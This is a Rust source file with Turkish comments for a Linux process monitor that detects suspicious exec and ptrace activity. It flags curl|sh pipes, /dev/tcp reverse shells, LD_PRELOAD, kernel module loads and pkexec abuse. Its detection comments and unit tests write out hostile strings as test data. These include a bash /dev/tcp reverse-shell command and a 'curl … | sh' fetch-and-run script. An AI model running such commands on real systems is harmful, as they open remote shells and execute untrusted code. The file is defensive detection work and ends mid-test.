//! Süreç algılayıcısı: çekirdek süreç bağlayıcısı (netlink proc connector,
//! CAP_NET_ADMIN). Her `exec` ve `ptrace` bağlanması anında gelir; eBPF
//! gerektirmez. Olay yalnız bir işaret tetiklenirse üretilir (gürültüsüz).
//!
//! exec'te bakılanlar: geçici dizin/silinmiş ikili, komut satırı kalıpları
//! (curl|sh, base64|sh, /dev/tcp, nc -e…), boru ile curl→sh zinciri,
//! LD_PRELOAD, insmod/modprobe, tarayıcının kabuk/indirici başlatması,
//! geçici dizindeki/İndirilenler'deki betiğin yorumlayıcıyla çalıştırılması.

use crate::ag::surec_isaretleri;
use crate::izin::Izinler;
use crate::olay::{Olay, Tur};
use crate::proc::{self, Surec};
use crate::tara;
use serde_json::json;
use std::collections::HashSet;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::mpsc::Sender;
use std::sync::{Arc, Mutex, RwLock};
use std::time::Duration;

/// Aynı anda çalışabilecek `boru` (curl|sh) iş parçacığı sayısı.
const EN_COK_BORU: usize = 16;
static BORU_SAYISI: AtomicUsize = AtomicUsize::new(0);
/// Dönemsel /proc taraması aralığı.
const TARAMA_ARALIGI: Duration = Duration::from_secs(10);

/// Değerlendirilmiş süreçler: (pid, başlangıç). Tarama aynı süreci exec
/// olayında zaten bildirildiyse yeniden bildirmez.
type Gorulen = Arc<Mutex<HashSet<(i32, u64)>>>;

const NETLINK_CONNECTOR: i32 = 11;
const CN_IDX_PROC: u32 = 1;
const CN_VAL_PROC: u32 = 1;
const PROC_CN_MCAST_LISTEN: u32 = 1;
const PROC_EVENT_EXEC: u32 = 0x0000_0002;
const PROC_EVENT_PTRACE: u32 = 0x0000_0100;
const NLMSG_DONE: u16 = 3;

#[derive(Debug, PartialEq, Eq)]
pub enum CekirdekOlayi {
    Exec { pid: i32, tgid: i32 },
    Ptrace { pid: i32, tgid: i32, izleyen_pid: i32, izleyen_tgid: i32 },
}

/// nlmsghdr(16) + cn_msg(20) + proc_event{what,cpu,ts(8), union}.
pub fn ileti_ayristir(b: &[u8]) -> Option<CekirdekOlayi> {
    let u32_al = |o: usize| b.get(o..o + 4).map(|x| u32::from_ne_bytes(x.try_into().unwrap()));
    let idx = u32_al(16)?;
    if idx != CN_IDX_PROC {
        return None;
    }
    let ne = u32_al(36)?;
    let v = 36 + 16;
    let i = |o: usize| u32_al(v + o).map(|x| x as i32);
    match ne {
        PROC_EVENT_EXEC => Some(CekirdekOlayi::Exec { pid: i(0)?, tgid: i(4)? }),
        PROC_EVENT_PTRACE => Some(CekirdekOlayi::Ptrace { pid: i(0)?, tgid: i(4)?, izleyen_pid: i(8)?, izleyen_tgid: i(12)? }),
        _ => None,
    }
}

fn baglayici_soketi() -> std::io::Result<i32> {
    unsafe {
        let fd = libc::socket(libc::AF_NETLINK, libc::SOCK_DGRAM | libc::SOCK_CLOEXEC, NETLINK_CONNECTOR);
        if fd < 0 {
            return Err(std::io::Error::last_os_error());
        }
        let mut adr: libc::sockaddr_nl = std::mem::zeroed();
        adr.nl_family = libc::AF_NETLINK as u16;
        adr.nl_groups = CN_IDX_PROC;
        adr.nl_pid = 0;
        if libc::bind(fd, (&adr as *const libc::sockaddr_nl).cast(), std::mem::size_of::<libc::sockaddr_nl>() as u32) < 0 {
            let e = std::io::Error::last_os_error();
            libc::close(fd);
            return Err(e);
        }
        let boy: libc::c_int = 8 * 1024 * 1024;
        libc::setsockopt(fd, libc::SOL_SOCKET, libc::SO_RCVBUFFORCE, (&boy as *const i32).cast(), 4);
        // Abonelik iletisi.
        let mut m = Vec::with_capacity(40);
        m.extend_from_slice(&40u32.to_ne_bytes()); // nlmsg_len
        m.extend_from_slice(&NLMSG_DONE.to_ne_bytes()); // nlmsg_type
        m.extend_from_slice(&0u16.to_ne_bytes()); // flags
        m.extend_from_slice(&0u32.to_ne_bytes()); // seq
        m.extend_from_slice(&(libc::getpid() as u32).to_ne_bytes()); // pid
        m.extend_from_slice(&CN_IDX_PROC.to_ne_bytes());
        m.extend_from_slice(&CN_VAL_PROC.to_ne_bytes());
        m.extend_from_slice(&0u32.to_ne_bytes()); // seq
        m.extend_from_slice(&0u32.to_ne_bytes()); // ack
        m.extend_from_slice(&4u16.to_ne_bytes()); // len
        m.extend_from_slice(&0u16.to_ne_bytes()); // flags
        m.extend_from_slice(&PROC_CN_MCAST_LISTEN.to_ne_bytes());
        if libc::send(fd, m.as_ptr().cast(), m.len(), 0) < 0 {
            let e = std::io::Error::last_os_error();
            libc::close(fd);
            return Err(e);
        }
        Ok(fd)
    }
}

pub struct SurecIzleyici {
    gonder: Sender<Olay>,
    izinler: Arc<RwLock<Izinler>>,
    kendi_pid: i32,
    /// `calistirma_politikasi = engelle`: fanotify'ın göremediği dinamik
    /// bağlayıcı yoluyla çalıştırmayı burada durdur.
    engelle: bool,
    gorulen: Gorulen,
}

const HATA_AYIKLAYICILAR: &[&str] = &["gdb", "strace", "ltrace", "lldb", "perf", "valgrind", "rr", "gdbserver"];

impl SurecIzleyici {
    pub fn yeni(gonder: Sender<Olay>, izinler: Arc<RwLock<Izinler>>, engelle: bool) -> Self {
        SurecIzleyici { gonder, izinler, kendi_pid: std::process::id() as i32, engelle, gorulen: Default::default() }
    }

    pub fn calis(self) {
        let fd = match baglayici_soketi() {
            Ok(fd) => fd,
            Err(e) => {
                let _ = self.gonder.send(Olay::yeni(
                    Tur::KalkanDurumu,
                    "surec",
                    format!("Süreç izleme başlatılamadı: {e}"),
                    json!({"hata": e.to_string()}),
                ));
                return;
            }
        };
        // Dönemsel tarama: kaybolan exec olayları (ENOBUFS) ve geçici dizindeki
        // bir imajdan fork edilip hiç exec olayı üretmeyen işçiler için.
        let (tara_tx, tara_rx) = std::sync::mpsc::sync_channel::<()>(1);
        {
            let gonder = self.gonder.clone();
            let izinler = self.izinler.clone();
            let gorulen = self.gorulen.clone();
            let kendi = self.kendi_pid;
            let _ = std::thread::Builder::new().name("surec-tarama".into()).spawn(move || loop {
                let _ = tara_rx.recv_timeout(TARAMA_ARALIGI);
                let izin = izinler.read().map(|i| i.clone()).unwrap_or_default();
                for o in donemsel_tarama(&izin, &gorulen, kendi) {
                    let _ = gonder.send(o);
                }
            });
        }
        let mut tampon = vec![0u8; 8192];
        loop {
            let n = unsafe { libc::recv(fd, tampon.as_mut_ptr().cast(), tampon.len(), 0) };
            if n <= 0 {
                let e = std::io::Error::last_os_error();
                if e.raw_os_error() == Some(libc::ENOBUFS) {
                    let _ = tara_tx.try_send(());
                    let _ = self.gonder.send(Olay::yeni(
                        Tur::KalkanDurumu,
                        "surec-tasma",
                        "Süreç olayları taştı; çalışan süreçler yeniden taranıyor",
                        json!({}),
                    )
                    .isaret("izleme_kaybi"));
                }
                continue;
            }
            match ileti_ayristir(&tampon[..n as usize]) {
                Some(CekirdekOlayi::Exec { pid, tgid }) if pid == tgid => self.exec(pid),
                Some(CekirdekOlayi::Ptrace { tgid, izleyen_tgid, .. }) if izleyen_tgid > 0 => self.ptrace(tgid, izleyen_tgid),
                _ => {}
            }
        }
    }

    fn exec(&self, pid: i32) {
        let Some(s) = Surec::oku(pid) else { return };
        // `curl … | sh`: kabuk exec olduğu anda indirici henüz exec olmamış
        // olabilir (yarış). İndirici tarafında da bak: stdout'u boruysa kısa
        // süre sonra borunun okuyanını değerlendir.
        let boru_var = proc::INDIRICILER.contains(&proc::yalin_ad(&s.ad))
            && proc::fd_hedefi(pid, 1).is_some_and(|h| h.starts_with("pipe:"));
        if boru_var && BORU_SAYISI.fetch_add(1, Ordering::SeqCst) >= EN_COK_BORU {
            // Sınır dolu: bu zincirin indirici tarafı atlanır (kabuk tarafı yine bakılır).
            BORU_SAYISI.fetch_sub(1, Ordering::SeqCst);
        } else if boru_var {
            let gonder = self.gonder.clone();
            let izinler = self.izinler.clone();
            let ppid = s.ppid;
            struct Birak;
            impl Drop for Birak {
                fn drop(&mut self) {
                    BORU_SAYISI.fetch_sub(1, Ordering::SeqCst);
                }
            }
            let r = std::thread::Builder::new().name("boru".into()).spawn(move || {
                let _birak = Birak;
                std::thread::sleep(std::time::Duration::from_millis(200));
                let Some(boru) = proc::fd_hedefi(pid, 1) else { return };
                for kardes in proc::cocuklar(ppid) {
                    if kardes == pid || proc::fd_hedefi(kardes, 0).as_deref() != Some(boru.as_str()) {
                        continue;
                    }
                    let Some(k) = Surec::oku(kardes) else { continue };
                    // exec etmemiş alt kabuk (ör. `curl | kabuk_fonksiyonu`) ebeveyninin
                    // komut satırını taşır; gerçek `| sh` exec ettiği için farklıdır.
                    let alt_kabuk = Surec::oku(ppid).is_some_and(|e| e.komut == k.komut);
                    if !alt_kabuk && (proc::kabuk_mu(&k.ad) || proc::yorumlayici_mi(&k.ad)) {
                        let izin = izinler.read().map(|i| i.clone()).unwrap_or_default();
                        if let Some(o) = exec_degerlendir(&k, &izin) {
                            let _ = gonder.send(o);
                        }
                    }
                }
            });
            if r.is_err() {
                BORU_SAYISI.fetch_sub(1, Ordering::SeqCst);
            }
        }
        if let Some(b) = proc::baslangic(pid) {
            if let Ok(mut g) = self.gorulen.lock() {
                g.insert((pid, b));
            }
        }
        let izin = self.izinler.read().map(|i| i.clone()).unwrap_or_default();
        if let Some(mut o) = exec_degerlendir(&s, &izin) {
            if self.engelle && yukleyici_durdurulmali(&o, &izin) {
                // fanotify yalnız execve edilen dosyayı (ld.so, sistem yolu) görür;
                // bağlayıcının mmap ettiği yük için izin sorulmaz. Geç de olsa durdur.
                if unsafe { libc::kill(pid, libc::SIGKILL) } == 0 {
                    o = o.isaret("engellendi");
                    let ne = if o.var_mi("bellek_ici_calistirma") { "bellekten (memfd)" } else { "dinamik bağlayıcıyla" };
                    o.baslik = format!("{} — {ne} çalıştırma durduruldu", o.baslik);
                }
            }
            let _ = self.gonder.send(o);
        }
    }

    fn ptrace(&self, hedef: i32, izleyen: i32) {
        let h = Surec::oku(hedef);
        let i = Surec::oku(izleyen);
        let iad = i.as_ref().map(|s| proc::yalin_ad(&s.ad).to_string()).unwrap_or_default();
        let mut o = Olay::yeni(
            Tur::PtraceEnjeksiyon,
            format!("{} -> {}", i.as_ref().map(|s| s.yol.as_str()).unwrap_or("?"), h.as_ref().map(|s| s.yol.as_str()).unwrap_or("?")),
            format!("{iad} → PID {hedef} (ptrace)"),
            json!({"izleyen": i.as_ref().map(Surec::json), "hedef": h.as_ref().map(Surec::json),
                   "surec": i.as_ref().map(Surec::json)}),
        );
        if HATA_AYIKLAYICILAR.contains(&iad.as_str()) {
            o = o.isaret("hata_ayiklayici");
        }
        if h.as_ref().is_some_and(|h| h.ppid == izleyen) {
            o = o.isaret("cocuguna");
        }
        if hedef == self.kendi_pid {
            o = o.isaret("kalkan_hedef");
        }
        if let (Some(h), Some(i)) = (&h, &i) {
            if h.uid != i.uid {
                o = o.isaret("kullanici_disi");
            }
            if proc::tarayici_mi(&h.ad) && !proc::guvenilir_tarayici(i) {
                o = o.isaret("tarayici_profil_erisimi");
            }
        }
        o = surec_isaretleri(o, i.as_ref());
        let _ = self.gonder.send(o);
    }
}

/// `pkexec [seçenekler] <program>`: süreç gerçekten /usr/bin/pkexec mi ve
/// program root'a ait, başkalarınca yazılamayan bir sistem dosyası mı.
fn pkexec_sistem_programi(s: &Surec) -> bool {
    use std::os::unix::fs::MetadataExt;
    if s.kimlik_uyusmaz || s.exe_sahip != Some(0) || !matches!(s.yol.as_str(), "/usr/bin/pkexec" | "/bin/pkexec") {
        return false;
    }
    let mut a = s.argv.iter().skip(1);
    let program = loop {
        match a.next().map(String::as_str) {
            Some("--user" | "-u") => {
                a.next();
            }
            Some(x) if x.starts_with("--") => {}
            Some(x) => break x,
            None => return false,
        }
    };
    if !program.starts_with('/') || !proc::sistem_yolu_mu(program) || program.contains("/../") || proc::kabuk_mu(program) || proc::yorumlayici_mi(program) {
        return false;
    }
    std::fs::metadata(program).is_ok_and(|m| m.is_file() && m.uid() == 0 && m.mode() & 0o022 == 0)
}

/// exec anındaki saf değerlendirme (test edilebilir). `None` = sessiz.
pub fn exec_degerlendir(s: &Surec, izin: &Izinler) -> Option<Olay> {
    let mut isaretler: Vec<&'static str> = Vec::new();
    let mut tur = Tur::SupheliCalistirma;
    let mut veri = json!({"surec": s.json()});

    if proc::gecici_mi(&s.yol) {
        isaretler.push("gecici_dizin");
    }
    if s.taklit_mi() {
        isaretler.push("yol_kimlik_uyusmaz");
    }
    // memfd_create + fexecve: diske hiç yazılmayan yük. fanotify bunu göremez
    // (çekirdek iç dosya sistemine işaret konamaz); burada işaretlenir.
    if s.yol.starts_with("/memfd:") {
        isaretler.push("bellek_ici_calistirma");
        if let Ok(mut f) = std::fs::File::open(format!("/proc/{}/exe", s.pid)) {
            veri["sha256"] = json!(crate::sha256::dosya_ozeti(&mut f, 16 * 1024 * 1024));
        }
    }
    if s.supheli_silinmis() {
        isaretler.push("silinmis_ikili");
    }
    // Modül yükleme aşağıda argümanlara bakılarak ayrıca değerlendirilir (-r hariç).
    isaretler.extend(tara::komut_isaretleri(&s.komut).into_iter().filter(|i| *i != "modul_yukleme"));
    // pkexec'in kendisi root'a ait bir sistem programını (paket yöneticisi
    // yardımcısı vb.) çalıştırıyorsa yetki kararını Polkit verir: argv'deki
    // "pkexec" kalıbı burada saldırı sayılmaz. Kabuk/yorumlayıcı hariç.
    if s.ad == "pkexec" {
        if s.argv.is_empty() {
            // argc == 0 (CVE-2021-4034 "pwnkit" biçimi).
            if !isaretler.contains(&"yetki_yukseltme") {
                isaretler.push("yetki_yukseltme");
            }
        } else if pkexec_sistem_programi(s) {
            isaretler.retain(|i| *i != "yetki_yukseltme");
        }
    }

    // Yorumlayıcıyla çalıştırılan betik dosyası: `bash /tmp/x.sh`, `python3 ~/İndirilenler/a.py`,
    // `cd /tmp; bash x.sh`, `ld-linux-x86-64.so.2 /tmp/x`. Argv metnine değil, yorumlayıcının
    // gerçekten açacağı dosyaya (sürecin cwd/kökü üzerinden kanonik yol) bakılır.
    if proc::kabuk_mu(&s.ad) || proc::yorumlayici_mi(&s.ad) || proc::yukleyici_mi(&s.yol) {
        let yukleyici = proc::yukleyici_mi(&s.yol) || proc::yukleyici_mi(&s.ad);
        let aday = betik_argumani(s, yukleyici).and_then(|a| proc::betik_yolu(s.pid, a));
        if let Some(betik) = aday.filter(|y| {
            proc::gecici_mi(y) || proc::indirme_dizininde_mi(y) || proc::dunya_yazilabilir_dizinde_mi(y)
        }) {
            isaretler.push(if proc::indirme_dizininde_mi(&betik) { "indirme_dizini" } else { "gecici_dizin" });
            isaretler.push("kabuk");
            // Bağ izlemeden, FIFO'da beklemeden, yalnız düzenli dosya. İçerik
            // taraması ve karantina hedefi yalnız dosya süreci çalıştıranınsa
            // (ya da süreç root ise): argv'ye başka kullanıcının dosyasını yazmak
            // onun dosyası için karantina önerisi ya da içerik işareti üretmesin.
            use std::os::unix::fs::MetadataExt;
            if let Ok(mut f) = crate::guvenli::duzenli_ac(&betik) {
                let sahibin = f.metadata().is_ok_and(|m| s.uid == 0 || m.uid() == s.uid);
                if sahibin {
                    if let Ok(r) = tara::rapor(&betik, &mut f) {
                        isaretler.extend(r.isaretler.iter().filter(|i| **i != "calistirilabilir"));
                    }
                    if yukleyici {
                        veri["sha256"] = json!(crate::sha256::dosya_ozeti(&mut f, 16 * 1024 * 1024));
                    }
                    veri["betik"] = json!(betik);
                    if yukleyici {
                        veri["yukleyici_hedefi"] = json!(betik);
                    }
                }
            }
        }
        // curl ... | sh : kabuğun stdin'i bir boru ve borunun yazanı indirici.
        if let Some(indirici) = boru_kaynagi(s) {
            isaretler.push("curl_pipe_sh");
            veri["boru_kaynagi"] = indirici.json();
        }
    }

    // LD_PRELOAD
    if let Some(on) = proc::ortam(s.pid, "LD_PRELOAD").filter(|v| !v.trim().is_empty()) {
        let hepsi_izinli = on.split([':', ' ']).filter(|x| !x.is_empty()).all(|x| izin.onyukleme.contains(x));
        if !hepsi_izinli {
            tur = Tur::LdPreload;
            isaretler.push("ld_preload_env");
            if on.split([':', ' ']).any(proc::gecici_mi) {
                isaretler.push("gecici_dizin");
            }
            veri["ld_preload"] = json!(on);
        }
    }

    // Modül yükleme (çekirdeğin kendi modprobe çağrıları — ebeveyn kthreadd — hariç).
    let ad = proc::yalin_ad(&s.ad);
    if matches!(ad, "insmod" | "modprobe" | "kmod") && s.ppid != 2 {
        let modul = s.argv.iter().skip(1).find(|a| !a.starts_with('-')).cloned().unwrap_or_default();
        if !s.argv.iter().any(|a| a == "-r" || a == "--remove") && !modul.is_empty() {
            tur = Tur::CekirdekModulu;
            isaretler.push("modul_yukleme");
            veri["modul"] = json!(modul);
        }
    }

    // Tarayıcının başlattığı kabuk/indirici/geçici ikili.
    let atalar = proc::atalar(s.pid, 6);
    if !proc::guvenilir_tarayici(s) && atalar.iter().any(|a| proc::tarayici_mi(&a.ad)) {
        let tehlikeli = proc::kabuk_mu(&s.ad)
            || proc::yorumlayici_mi(&s.ad)
            || proc::INDIRICILER.contains(&ad)
            || proc::gecici_mi(&s.yol)
            || proc::indirme_dizininde_mi(&s.yol);
        if tehlikeli {
            if tur == Tur::SupheliCalistirma {
                tur = Tur::TarayiciRiski;
            }
            isaretler.push("tarayici_alt_sureci");
        }
    }

    if isaretler.is_empty() {
        return None;
    }
    // Tek başına "kabuk" ya da "indirme_dizini" (bash ~/İndirilenler/x.sh hiç
    // kalıp içermiyorsa) yine bildirilir ama düşük puanla; yalnız "root" yok.
    if s.uid == 0 {
        isaretler.push("root");
    }
    if izin.surec_izinli(s.izin_yolu()) {
        isaretler.push("izinli");
    }
    veri["agac"] = proc::agac_json(&atalar);
    let baslik = format!("{} çalıştırıldı", s.ikili_adi());
    let mut o = Olay::yeni(tur, "", baslik, veri).isaretler(isaretler);
    o.ozne = format!("{} {}", s.yol, o.isaretler.join(","));
    // Modül olayı /proc/modules denetimiyle aynı özneyi taşısın (tek uyarı).
    if let Some(m) = o.veri.get("modul").and_then(|m| m.as_str()) {
        o.ozne = format!("modul {}", modul_adi(m));
    }
    Some(o)
}

/// Çalışan süreçleri tarar: imajı geçici dizinde/İndirilenler'de/silinmiş ya
/// da kabuk/yorumlayıcı olan ve daha önce değerlendirilmemiş süreçleri
/// exec kurallarıyla değerlendirir.
pub fn donemsel_tarama(izin: &Izinler, gorulen: &Gorulen, kendi_pid: i32) -> Vec<Olay> {
    let mut canli = HashSet::new();
    let mut sonuc = Vec::new();
    for pid in proc::tum_pidler() {
        if pid == kendi_pid {
            continue;
        }
        let Some(b) = proc::baslangic(pid) else { continue };
        canli.insert((pid, b));
        if gorulen.lock().map(|g| g.contains(&(pid, b))).unwrap_or(true) {
            continue;
        }
        if let Ok(mut g) = gorulen.lock() {
            g.insert((pid, b));
        }
        // Çekirdek iş parçacıklarının exe'si yok.
        let Ok(exe) = std::fs::read_link(format!("/proc/{pid}/exe")) else { continue };
        let exe = exe.to_string_lossy();
        let comm = std::fs::read_to_string(format!("/proc/{pid}/comm")).unwrap_or_default();
        let aday = proc::gecici_mi(&exe)
            || proc::indirme_dizininde_mi(&exe)
            || proc::silinmis_supheli_mi(&exe)
            || proc::dunya_yazilabilir_dizinde_mi(exe.trim_end_matches(" (deleted)"))
            || proc::kabuk_mu(comm.trim())
            || proc::yorumlayici_mi(comm.trim())
            || proc::yukleyici_mi(&exe);
        if !aday {
            continue;
        }
        let Some(s) = Surec::oku(pid) else { continue };
        if let Some(mut o) = exec_degerlendir(&s, izin) {
            o.veri["kaynak"] = json!("donemsel_tarama");
            o.baslik = format!("{} (dönemsel taramada bulundu)", o.baslik);
            sonuc.push(o);
        }
    }
    if let Ok(mut g) = gorulen.lock() {
        g.retain(|k| canli.contains(k));
    }
    sonuc
}

/// `engelle` politikasında fanotify'ın göremediği çalıştırma: dinamik
/// bağlayıcıyla geçici dizinden/İndirilenler'den ELF ya da memfd'den
/// çalıştırma; izin listesinde (`dosya <sha256>`) değilse durdurulur.
pub fn yukleyici_durdurulmali(o: &Olay, izin: &Izinler) -> bool {
    let bagdayici = o.veri.get("yukleyici_hedefi").is_some() && (o.var_mi("gecici_dizin") || o.var_mi("indirme_dizini"));
    (bagdayici || o.var_mi("bellek_ici_calistirma"))
        && !o.var_mi("izinli")
        && !o.veri.get("sha256").and_then(|h| h.as_str()).is_some_and(|h| izin.dosya.contains(h))
}

/// Yorumlayıcının çalıştıracağı betik argümanı: seçenekleri (ve değer alan
/// seçeneklerin değerlerini) atlayıp ilk konumsal argüman. Komut metni kipinde
/// (`sh -c`, `python3 -m`, `perl -e`) ve bağlayıcının `--list/--verify`
/// kipinde dosya yoktur.
fn betik_argumani(s: &Surec, yukleyici: bool) -> Option<&str> {
    const DEGERLI: &[&str] = &[
        "--rcfile", "--init-file", "-o", "-O", "-I", "-W", "-X", "-M", "-r",
        "--library-path", "--preload", "--argv0", "--audit", "--glibc-hwcaps-prepend", "--glibc-hwcaps-mask",
    ];
    let y = proc::yalin_ad(&s.ad);
    let komut_harfleri = if yukleyici {
        ""
    } else if proc::kabuk_mu(&s.ad) {
        "c"
    } else if y.starts_with("python") {
        "cm"
    } else if matches!(y, "perl" | "ruby" | "lua") {
        "eE"
    } else if y == "node" {
        "ep"
    } else if y == "php" {
        "r"
    } else {
        ""
    };
    let mut it = s.argv.iter().skip(1).take(32);
    while let Some(a) = it.next() {
        if a == "--" {
            return it.next().map(String::as_str);
        }
        if let Some(uzun) = a.strip_prefix("--") {
            if yukleyici && matches!(uzun, "list" | "verify" | "help" | "version") {
                return None;
            }
            if matches!(uzun, "eval" | "print" | "command") {
                return None;
            }
            if DEGERLI.contains(&a.as_str()) {
                it.next();
            }
            continue;
        }
        if let Some(kisa) = a.strip_prefix('-').filter(|k| !k.is_empty()) {
            if kisa.chars().any(|c| komut_harfleri.contains(c)) {
                return None;
            }
            if DEGERLI.contains(&a.as_str()) {
                it.next();
            }
            continue;
        }
        return Some(a.as_str());
    }
    None
}

/// `/tmp/rk.ko` → `rk`, `snd-dummy` → `snd_dummy` (/proc/modules biçimi).
pub fn modul_adi(arg: &str) -> String {
    let ad = arg.rsplit('/').next().unwrap_or(arg);
    let ad = ad.split(".ko").next().unwrap_or(ad);
    ad.replace('-', "_")
}

/// Kabuğun stdin'i `pipe:[X]` ise, aynı borunun yazma ucunu (fd 1) tutan
/// kardeş indiriciyi bulur.
fn boru_kaynagi(s: &Surec) -> Option<Surec> {
    let stdin = proc::fd_hedefi(s.pid, 0)?;
    if !stdin.starts_with("pipe:") {
        return None;
    }
    for kardes in proc::cocuklar(s.ppid) {
        if kardes == s.pid {
            continue;
        }
        if proc::fd_hedefi(kardes, 1).as_deref() == Some(stdin.as_str()) {
            let k = Surec::oku(kardes)?;
            if proc::INDIRICILER.contains(&proc::yalin_ad(&k.ad)) {
                return Some(k);
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ileti(ne: u32, alanlar: &[u32]) -> Vec<u8> {
        let mut b = vec![0u8; 36];
        b[16..20].copy_from_slice(&CN_IDX_PROC.to_ne_bytes());
        b.extend_from_slice(&ne.to_ne_bytes());
        b.extend_from_slice(&0u32.to_ne_bytes());
        b.extend_from_slice(&0u64.to_ne_bytes());
        for a in alanlar {
            b.extend_from_slice(&a.to_ne_bytes());
        }
        b
    }

    #[test]
    fn ileti_ayristirma() {
        assert_eq!(ileti_ayristir(&ileti(PROC_EVENT_EXEC, &[10, 10])), Some(CekirdekOlayi::Exec { pid: 10, tgid: 10 }));
        assert_eq!(
            ileti_ayristir(&ileti(PROC_EVENT_PTRACE, &[5, 5, 9, 9])),
            Some(CekirdekOlayi::Ptrace { pid: 5, tgid: 5, izleyen_pid: 9, izleyen_tgid: 9 })
        );
        assert_eq!(ileti_ayristir(&ileti(1, &[1, 1, 2, 2])), None);
    }

    fn surec(yol: &str, argv: &[&str]) -> Surec {
        Surec {
            pid: i32::MAX - 7, // olmayan pid: /proc okumaları boş döner
            ppid: 1,
            ad: yol.rsplit('/').next().unwrap().chars().take(15).collect(),
            komut: argv.join(" "),
            argv: argv.iter().map(|s| s.to_string()).collect(),
            yol: yol.into(),
            uid: 1000,
            tracer: 0,
            kimlik_uyusmaz: false,
            exe_sahip: Some(0),
        }
    }

    #[test]
    fn exec_kurallari() {
        let i = Izinler::default();
        assert!(exec_degerlendir(&surec("/usr/bin/ls", &["ls", "-la"]), &i).is_none());
        let o = exec_degerlendir(&surec("/dev/shm/.x", &["/dev/shm/.x"]), &i).unwrap();
        assert!(o.var_mi("gecici_dizin"));
        let o = exec_degerlendir(&surec("/usr/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/1.2.3.4/9 0>&1"]), &i).unwrap();
        assert!(o.var_mi("dev_tcp"));
        assert!(crate::kural::degerlendir(&o).skor >= 80);
        let o = exec_degerlendir(&surec("/usr/sbin/insmod", &["insmod", "/tmp/rk.ko"]), &i).unwrap();
        assert_eq!(o.tur, Tur::CekirdekModulu);
        assert_eq!(o.ozne, "modul rk");
        assert_eq!(modul_adi("snd-dummy"), "snd_dummy");
        assert!(exec_degerlendir(&surec("/usr/sbin/modprobe", &["modprobe", "-r", "x"]), &i).is_none());
        let izin = Izinler::ayristir("surec /dev/shm/.x");
        assert_eq!(crate::kural::degerlendir(&exec_degerlendir(&surec("/dev/shm/.x", &["x"]), &izin).unwrap()).skor, 0);
        // Yolu başka bir dosyayı gösteren (ad alanında bağlanmış) süreç izin listesinden yararlanamaz.
        let izin = Izinler::ayristir("surec /usr/bin/true");
        let mut t = surec("/usr/bin/true", &["true"]);
        t.kimlik_uyusmaz = true;
        t.exe_sahip = Some(1000);
        let o = exec_degerlendir(&t, &izin).unwrap();
        assert!(o.var_mi("yol_kimlik_uyusmaz"));
        assert!(!o.var_mi("izinli"));
        assert!(crate::kural::degerlendir(&o).skor >= 60);
    }

    #[test]
    fn pkexec_sistem_yardimcisi_sessiz() {
        let i = Izinler::default();
        // Polkit'in onayladığı root'a ait sistem programı: alarm yok.
        assert!(exec_degerlendir(&surec("/usr/bin/pkexec", &["pkexec", "/usr/bin/true"]), &i).is_none());
        assert!(exec_degerlendir(&surec("/usr/bin/pkexec", &["pkexec", "--disable-internal-agent", "/usr/bin/true", "--x"]), &i).is_none());
        // Kabuk, geçici dizin ya da göreli yol: işaretlenir.
        for argv in [&["pkexec", "/usr/bin/bash", "-c", "id"][..], &["pkexec", "/tmp/x"], &["pkexec", "true"]] {
            let o = exec_degerlendir(&surec("/usr/bin/pkexec", argv), &i).unwrap_or_else(|| panic!("{argv:?}"));
            assert!(o.var_mi("yetki_yukseltme"), "{argv:?}");
        }
        // argc == 0 (pwnkit).
        assert!(exec_degerlendir(&surec("/usr/bin/pkexec", &[]), &i).unwrap().var_mi("yetki_yukseltme"));
        // Başka bir süreç adı altında "pkexec" geçen komut eskisi gibi.
        assert!(exec_degerlendir(&surec("/usr/bin/bash", &["bash", "-c", "pkexec /usr/bin/true"]), &i).unwrap().var_mi("yetki_yukseltme"));
    }

    #[test]
    fn donemsel_tarama_gecici_imaji_bir_kez_bulur() {
        // /tmp'deki bir ikiliden çalışan süreç (fork edilmiş işçi gibi exec olayı yok).
        let d = std::env::temp_dir().join(format!("kargu-tarama-{}", std::process::id()));
        std::fs::create_dir_all(&d).unwrap();
        std::fs::copy("/usr/bin/sleep", d.join("isci")).unwrap();
        let mut c = std::process::Command::new(d.join("isci")).arg("5").spawn().unwrap();
        std::thread::sleep(std::time::Duration::from_millis(200));
        let gorulen: Gorulen = Default::default();
        let i = Izinler::default();
        let bul = |v: Vec<Olay>| v.into_iter().any(|o| o.veri["surec"]["pid"] == c.id() && o.var_mi("gecici_dizin"));
        assert!(bul(donemsel_tarama(&i, &gorulen, 0)), "geçici dizindeki işçi bulunmalı");
        assert!(!bul(donemsel_tarama(&i, &gorulen, 0)), "aynı süreç ikinci kez bildirilmemeli");
        let _ = c.kill();
        let _ = c.wait();
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn betik_argumani_secimi() {
        let a = |ad: &str, argv: &[&str]| {
            let mut s = surec(ad, argv);
            s.ad = ad.into();
            betik_argumani(&s, proc::yukleyici_mi(ad)).map(str::to_string)
        };
        assert_eq!(a("bash", &["bash", "x.sh"]).as_deref(), Some("x.sh"));
        assert_eq!(a("bash", &["bash", "--rcfile", "/etc/bash.bashrc", "/tmp/x.sh"]).as_deref(), Some("/tmp/x.sh"));
        assert_eq!(a("bash", &["bash", "-e", "/tmp/x.sh"]).as_deref(), Some("/tmp/x.sh"));
        assert_eq!(a("bash", &["bash", "-lc", "ls /tmp/x"]), None);
        assert_eq!(a("perl", &["perl", "-I", "/usr/share/perl5", "/tmp/x.pl"]).as_deref(), Some("/tmp/x.pl"));
        assert_eq!(a("python3", &["python3", "-m", "http.server"]), None);
        assert_eq!(a("ld-linux-x86-64", &["ld-linux-x86-64.so.2", "--library-path", "/tmp", "/tmp/x"]).as_deref(), Some("/tmp/x"));
        assert_eq!(a("ld-linux-x86-64", &["ld-linux-x86-64.so.2", "--verify", "/tmp/x"]), None);
    }

    #[test]
    fn goreli_ve_kanonik_olmayan_betik_yollari() {
        // Bu süreç (test) gerçek: argv yolları onun cwd/kökü üzerinden çözülür.
        let pid = std::process::id() as i32;
        let d = std::env::temp_dir().join(format!("kargu-surec-{pid}"));
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join("x.sh"), "#!/bin/sh\ncurl http://ornek.invalid | sh\n").unwrap();
        let ad = d.file_name().unwrap().to_str().unwrap().to_string();
        let i = Izinler::default();
        for arg in [format!("/tmp//{ad}/x.sh"), format!("/var/../tmp/{ad}/x.sh"), format!("/tmp/./{ad}/x.sh")] {
            let mut s = surec("/usr/bin/bash", &["bash", &arg]);
            s.pid = pid;
